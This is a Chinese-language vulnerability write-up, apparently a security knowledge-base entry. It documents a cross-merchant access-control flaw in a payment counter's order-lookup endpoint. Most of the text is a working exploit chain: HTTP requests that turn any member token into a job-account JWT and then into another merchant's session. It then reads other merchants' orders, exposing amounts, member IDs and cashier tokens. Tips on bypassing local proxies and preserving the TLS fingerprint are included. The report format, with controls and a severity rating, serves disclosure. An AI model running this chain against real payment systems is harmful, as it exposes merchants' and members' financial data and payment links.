# 柜台订单读面 getPayOrderByMchOrderNo：按 mchOrderNo 无任何归属校验（跨会员 + 跨商户）

## 一句话结论
`GET /api/counter/front/merchant/getPayOrderByMchOrderNo?mchOrderNo=<单号>` **只校验 accessToken 是否有效，不校验 token 所属商户/会员与被查订单的归属**。
用 mchId=11001 商户签发的柜台会话 token（身份 1343673）挂 `Merchant: 10039` 头，传另一个商户会员（5076359）的 mchOrderNo，即返回该订单完整对象：
金额、`revenueAmount`（商户收入）、会员 ID、支付通道名、以及第三方收银台的 `takeOffParam`（含 order 与 token，可直达真实支付页）。

同批 `getMemberInfo` 证明「身份仍锁在 token 自身」（返回的始终是 token 自带身份），
⇒ 缺陷在于**订单端点缺归属过滤**，不是「请求头决定身份」这类误读。

## 前置条件
1. 一枚可自注册的普通会员 A 的 member JWT（主站会员面；签名 key = SHA256("comprehensive-next-api-request:" + Authorization)，HMAC-SHA256 签带 `/api` 前缀的 path，头部 X-Request-Sign/x-ts/x-nonce）。
2. 能换出柜台会话 T_A：`GET /api/common/WalletCounter/JumpToPaymentList`（或 JumpToDeposit）→ 返回体里的 URL query **直接给出** `mchId / sourceMemberId / walletMemberId / accessToken`，不用猜。
3. 作业 JWT：`POST /api/counter/front/merchant/alipayJobLoginToken`（Bearer=T_A，**空体**）→ `data.loginUrl` 里是平台固定作业账号的 JWT（任意会员均可换出，见 kb#921）。
4. 用作业 JWT 调落地侧 `POST /api/v1/user/recharge/create`（空体 `{}`）→ 返回 `Data.depositUrl`，query 内是**另一个商户**（本例 11001）的 accessToken。
5. 一个目标商户的 mchOrderNo（自己用柜台 `placePayOrder` 建单即可得，形如 `D<channel><19位><商户码后缀>`；非强随机，但也不可遍历）。
6. `accessToken` **只 unquote 一次**（保留字面 `%2F` `%3D`）；全程直连 `curl --noproxy '*'`（建议 `--resolve <host>:443:<边缘IP>` 保 TLS 指纹）。

> 头名注意：本族报告/日志里常见把 `sourceMemberId` 写成被文本过滤器污染的
> `Soucommand execution validationMemberId`（`takeOffParam` 里的 `order=` 参数亦可能被插入杂串）。
> **复现时以浏览器/抓包原文为准，不要照抄被污染的字符串。**

## 请求链

### ① 取 A（会员 5076359 / mchId 10039）的柜台会话
```http
GET https://<API_HOST>/api/common/WalletCounter/JumpToPaymentList
Authorization: Bearer <A 的 member JWT>
x-signature: <guest key 离线签名>   x-ts: <ms>   x-nonce: <uuid>   X-Request-Sign: 1
Origin: https://<主站域名>
```
```text
200 / 645B
data = https://<COUNTER_HOST>/counter/payment-account/type-all?mchId=10039&sourceMemberId=5076359&accessToken=<raw>&walletMemberId=34074570
```
`accessToken` unquote 一次 → 304B，作 `T_A`。

### ② 换作业 JWT（任意会员均可，无绑定）
```http
POST https://<COUNTER_HOST>/api/counter/front/merchant/alipayJobLoginToken
Authorization: Bearer <T_A>
Merchant: 10039
sourceMemberId: 5076359
WalletMemberId: 34074570
Origin: https://<主站域名>
Content-Length: 0
```
```text
200 / 777B {"code":0,"data":{"loginUrl":"https://<WORKBENCH_HOST>?token=<JWT>"}}
JWT payload: nameidentifier=1343673 / merchant_code=<商户码>
```
（这步本身就是无调用者绑定的越权签发，详见 kb#921。）

### ③ 铸 mchId=11001 的柜台会话 T_B
```http
POST https://<USER_API_HOST>/api/v1/user/recharge/create
Authorization: Bearer <作业 JWT>
Content-Type: application/json

{}
```
```text
200 / 696B  Data.depositUrl = https://<COUNTER_HOST>/counter/deposit?mchId=11001&sourceMemberId=1343673&accessToken=<raw>&walletMemberId=34138301
```
unquote 一次 → 270B，作 `T_B`。

### ④ 决定性一发：11001 的 token 读出 10039 会员的订单
```http
GET https://<COUNTER_HOST>/api/counter/front/merchant/getPayOrderByMchOrderNo?mchOrderNo=<A 在 10039 的 mchOrderNo>
Authorization: Bearer <T_B（属 11001 商户，身份 1343673）>
Merchant: 10039
sourceMemberId: 5076359
MerchantMemberId: 5076359
WalletMemberId: 34074570
Origin: https://<主站域名>
```
```json
200 / 1579B
{"code":0,"msg":"操作成功","data":{
  "orderNo":"2119872132484829186ZT",
  "mchId":10039,
  "sourceMemberId":"5076359",
  "memberId":"29331973",
  "amount":10.00000000,
  "revenueAmount":8.00000000,
  "status":3,
  "statusDesc":"失败",
  "passageName":"米兰支付",
  "takeOffParam":"https://<第三方收银台>/cashier?mid=2&order=EH...&token=<REDACTED>"}}
```
**判据**：调用者 token 属 11001 商户、身份 1343673；返回订单 `mchId=10039`、`sourceMemberId=5076359` —— 会员边界与商户边界同时被越过。

## 必做配对对照（排除「头决定身份」的误读）
| 请求 | 结果 |
|---|---|
| T_B（属 11001）+ `Merchant: 10039` + 5076359 头组 → `GET .../getMemberInfo` | 200/153B `{"memberId":"29394591","sourceMemberId":"1343673",...}`（仍是 token 自己的 B 身份） |
| T_A（属 10039）+ `Merchant: 11001` + 1343673 头组 → 同端点 | 200/153B `{"memberId":"29331973","sourceMemberId":"5076359",...}`（仍是 A 自己） |

⇒ 身份不由头/参数决定；**同一套头在订单端点上却按 mchOrderNo 无过滤返回** ⇒ 缺陷确在订单读端点。

## 必做阴性对照（界定影响面）
- `T_B` + 10039/A 头组 → `GET /api/counter/front/payment/paymentList?mchId=10039&sourceMemberId=5076359&walletMemberId=34074570` → 200/31B `{"code":0,"data":[]}`
- `T_A` + 11001/B 头组 → 同端点 → 200/2623B，**md5 与本商户基线逐字节相同**（返回 A 自己的 5 条 USDT 收款方式）

⇒ 越权仅限订单读面，不是全柜台数据面失控 —— 影响面判定与定级依赖这一步，不要省。

## 影响与定级
任意持有柜台会话者（含只凭任意会员 token 就能换出的**固定作业账号会话**，且该会话可从 user-api 无限重铸），
只要知道/猜到 mchOrderNo，即可跨商户读取：金额、`revenueAmount`、订单状态、会员 `sourceMemberId/memberId`、支付通道名、
以及第三方收银台跳转 `takeOffParam`（含 order 与 token，可指向真实支付页）。

定 **high** 而非 critical 的理由：mchOrderNo 形如 `D<channel><19位><商户码后缀>`（时间戳+随机段+商户码），
非强随机但不可遍历。

## 证伪条件（换站/换批次必查）
- a) 若另一商户 token 读目标订单返回 `-20001`/无权限/`6102` → 越权不成立。
- b) 若返回对象的 `mchId/sourceMemberId` 与调用者 token 一致（即返回的是自己的单）→ 属正常同商户读取，非本缺陷。
- c) 若 `paymentList` 同批也跨商户读出对方数据 → 应升级为全柜台数据面失控，另行定级。

## 常见失败原因（踩坑清单）
1. **走本机代理** → 200 变 403/502/超时，最常见的假阴性来源。必须 `--noproxy '*'`。
2. **accessToken 解码次数错**：必须只 unquote 一次，保留字面 `%2F`/`%3D`；不 unquote 或解两次都拿不到会话。
3. **头组缺项**：`Merchant` / `sourceMemberId` / `WalletMemberId` 缺一即 `6102` 或 `9999`。
4. **单号被当凭据复用**：mchOrderNo 属某商户某会员，跨商户验证必须用**目标商户自己的单号**，不是调用者商户的单号。
5. **只打一发就结论**：必须同时给出 ④（越权读成立）、配对对照（身份锁 token）、阴性对照（paymentList 不越权）三组证据，否则无法排除误读。
6. **文本污染**：见上文「头名注意」，被污染的头名/参数名会直接导致 6102。

## 与既有条目/发现的关系
- 与 kb#921（`alipayJobLoginToken` 无绑定签发固定作业账号 JWT）配套：本条的 T_B 正是经它铸造，两条串起来即「任意会员 → 作业会话 → 跨商户会话 → 跨商户读订单」。
- 与 kb#874（`placePayOrder` 未支付即入资金台账）同属柜台资金面，但入口与影响不同：那条是写面建单，本条是读面越权。
- 若平台侧已存在同端点的「同商户两会员越权」记录，本条目是它的**跨商户适用面扩展**：
  调用 token 由另一商户签发仍可读出，说明缺失的不是"会员归属校验"而是"任何归属校验"，商户隔离同样不存在。
  合并计数时应并入同根因条目，而非单列。